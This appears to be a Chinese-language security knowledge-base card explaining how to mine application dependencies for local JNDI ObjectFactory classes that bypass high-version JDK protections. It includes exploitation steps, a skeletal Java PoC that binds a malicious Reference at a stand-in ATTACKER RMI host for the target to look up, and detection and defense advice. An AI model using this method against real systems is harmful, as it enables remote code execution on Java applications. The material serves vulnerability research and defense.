---
id: code-analysis-vuln-discovery-jndi-objectfactory-local-factory-mining
title: JNDI 高版本本地工厂挖掘：枚举依赖中实现 javax.naming.spi.ObjectFactory 的类，追踪 getObjectInstance 到 JDBC/JNDI/文件等危险 sink
type: scenario
domain: code-analysis
path: code-analysis/vuln-discovery/pattern
technique: jndi-objectfactory-local-factory-mining
aliases:
- JNDI 本地工厂挖掘
- ObjectFactory 枚举
- 高版本 JNDI 绕过工厂审计
- 依赖库 ObjectFactory 搜索
- NamingManager getObjectInstance sink
- 本地 Factory gadget 发现
tags:
- java
- jndi
- objectfactory
- local-factory
- gadget-mining
- source-audit
- code-review
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V857
  verified_at: '2026-11-16T11:24:28+08:00'
  notes: 已对照原文与 6 张截图核对：Ctrl+H 枚举 ObjectFactory→审计 getObjectInstance→RefAddr 驱动 Config→init=true 触发 init()→createPhysicalConnection 发起 JDBC 的挖掘流程、Druid 调用链、RMI ReferenceWrapper+H2 INIT PoC 均与图一致；具体 Druid 链由既有 verified 卡 web-java-deserialization-jndi-druid-datasource-factory-h2-init 覆盖，跳过建卡合理；本卡不绑定具体工厂、为发现方法论，与 dedup 候选（各具体工厂链）层级不同，保留。未验证点：PoC 为骨架示意，未复跑；原文 druid 1.2.8 为测试环境版本，未设 affected_versions 正确；无 CVE
---

## 一句话结论

JDK 高版本关闭远程 codebase 后，JNDI 绕过常依赖目标 classpath 里的本地 `ObjectFactory`；把应用依赖包拉齐后枚举所有实现 `javax.naming.spi.ObjectFactory` 的类，逐个审计 `getObjectInstance` 是否把 Reference 中的 `RefAddr` 属性转成 JDBC 连接、`InitialContext.lookup`、文件读写或反射实例化等危险操作，即可发现新的高版本 JNDI gadget 工厂。

## 原理

- JNDI `NamingManager.getObjectInstance` 处理 Reference 时优先用 `loadClassWithoutInit(factoryClassName)` 从本地 classpath 加载工厂类；只有当本地找不到且 `factoryClassLocation` 非空时才走远程 codebase，而高版本 JDK 的 `com.sun.jndi.ldap.object.trustURLCodebase` 默认 false。因此「本地工厂」是远程 codebase 失效后的主要绕过面。
- 本地工厂本身不是漏洞，危险在于工厂把攻击者可控的 Reference 属性（`RefAddr`）当作配置去执行副作用：连接 JDBC URL、发起新的 JNDI lookup、解析 XML、写文件、反射调用等。审计目标就是找「属性驱动器 → 危险 sink」的类。
- 已知的经典工厂（Tomcat BeanFactory/ResourceFactory、c3p0 JavaBeanObjectFactory、HikariJNDIFactory、ViburDBCPObjectFactory、DruidDataSourceFactory 等）都是按这个模式被发现的；第三方依赖中仍可能存在未被收录的同类工厂。
- 挖掘时要注意每个工厂的约束：`ref.getClassName()` 的校验值、RefAddr 属性名是否必须与 setter/Properties 键匹配、是否有 init/autoCommit 等触发开关、对象工厂过滤 `jdk.jndi.object.factoriesFilter` 是否限制。

## 触发条件

- 目标应用存在攻击者可控的 JNDI `lookup`（或可触发 `NamingManager.getObjectInstance` 的入口），JDK 为高版本（远程 codebase 默认禁用）。
- 目标 classpath 含某个实现 `javax.naming.spi.ObjectFactory` 的第三方类，其 `getObjectInstance` 能把属性转成危险操作。
- 攻击者能控制返回给目标 JNDI 客户端的数据（LDAP `javaNamingReference` 属性或 RMI `ReferenceWrapper`）。

## 利用步骤

1. 获取目标应用依赖清单（pom/gradle、WEB-INF/lib、Spring Boot fat jar、容器镜像），把 jar 拉齐到本地。
2. 用 IDE 全局搜索 `implements javax.naming.spi.ObjectFactory`（Ctrl+H）或对 jar 批量反编译/字节码扫描，列出全部实现类。
3. 对每个实现类审计 `getObjectInstance(Object, Name, Context, Hashtable, Attributes)`：
   - 是否校验 `ref.getClassName()`，期望值是什么；
   - 是否遍历 `RefAddr`/`getStringRefAddr` 把属性写入 Properties/字段；
   - 后续是否调用 `Driver.connect(url)`/`DataSource.getConnection`、`InitialContext.lookup`、`XMLDecoder/SAXReader`、`FileOutputStream`、`Class.forName/newInstance`、`ScriptEngine.eval` 等 sink；
   - 是否有 `init=true`、`autoCommit` 等触发开关。
4. 构造 Reference：`className` 用工厂校验的期望值，`factoryClassName` 用目标本地工厂全名，`factoryClassLocation` 留空强制本地加载，`RefAddr` 按审计到的属性名填入危险值（如 JDBC URL）。
5. 通过 LDAP（`javaNamingReference`/`javaFactory` 属性）或 RMI（绑定 `ReferenceWrapper`）返回该 Reference，让目标执行 `lookup`，确认 sink 被触发（DNS/HTTP 回带、命令执行或文件落地）。
6. 若 sink 依赖的驱动/库不在 classpath，换目标已有驱动的同类属性（H2/MySQL/PostgreSQL 等）或改用其他工厂。

## PoC

发现模式的骨架（以某 JDBC 连接池工厂为例，具体工厂替换为目标依赖中的类）：

```java
// 1) 枚举候选：IDE 中对 javax.naming.spi.ObjectFactory 执行 Find Usages / Implementations
//    或对依赖 jar 反编译后检索 "implements javax.naming.spi.ObjectFactory"

// 2) 审计 getObjectInstance：
//    Reference ref = (Reference) obj;
//    if (!"javax.sql.DataSource".equals(ref.getClassName())) return null;
//    Properties p = new Properties();
//    for (String key : ALL_PROPERTIES) { RefAddr a = ref.get(key); if (a != null) p.setProperty(key, a.getContent().toString()); }
//    return createDataSourceInternal(p);   // config -> init -> Driver.connect(url)

// 3) 构造 Reference 并通过 RMI/LDAP 投递：
Reference ref = new Reference("javax.sql.DataSource", "<目标本地工厂全名>", null);
ref.add(new StringRefAddr("driverClassName", "org.h2.Driver"));
ref.add(new StringRefAddr("url", "jdbc:h2:mem:test;INIT=<危险初始化语句>"));
ref.add(new StringRefAddr("init", "true"));
Naming.bind("rmi://ATTACKER:8883/exp", new ReferenceWrapper(ref));
```

目标侧：`new InitialContext().lookup("rmi://ATTACKER:8883/exp")`（或 LDAP 等价入口）。

## 变体与关联

- 具体工厂链见 [[web-java-deserialization-jndi-druid-datasource-factory-h2-init]]（DruidDataSourceFactory + H2 INIT）、[[web-java-deserialization-jndi-high-version-beanfactory-el]]、[[web-java-deserialization-jndi-high-version-c3p0-javabeanobjectfactory]]、[[web-java-deserialization-jndi-hikaricp-metricregistry-hikarijndifactory]]、[[web-java-deserialization-jndi-viburdbcp-objectfactory-jdbc]] 等。
- 变体：工厂可在本地 classpath 不存在时回退远程 codebase（低版本 JDK），或经 `ResourceFactory`/`LookupFactory` 二次加载任意 factory 属性。
- 边界：`jdk.jndi.object.factoriesFilter` 禁止该类、工厂校验 className 不匹配、sink 依赖的库不在 classpath 时不成立；本地工厂需要攻击者能控制 JNDI Reference 返回内容。

## 检测与防御

- 检测：JNDI 客户端收到含本地工厂类名的 Reference；应用日志/流量中出现 `javaFactory`、`javaReferenceAddress` 与 JDBC URL/INIT 等属性；进程加载不常见工厂类后发起 JDBC 连接或二次 lookup。
- 防御：升级 JDK 并配置 `jdk.jndi.object.factoriesFilter` 白名单；JNDI lookup 不做用户可控输入；限制出站 LDAP/RMI；对依赖中的 ObjectFactory 实现做安全评审。
- 加固：禁用不必要的 JDBC 驱动与连接池工厂类；运行时监控 `NamingManager.getObjectInstance` 与子进程行为。
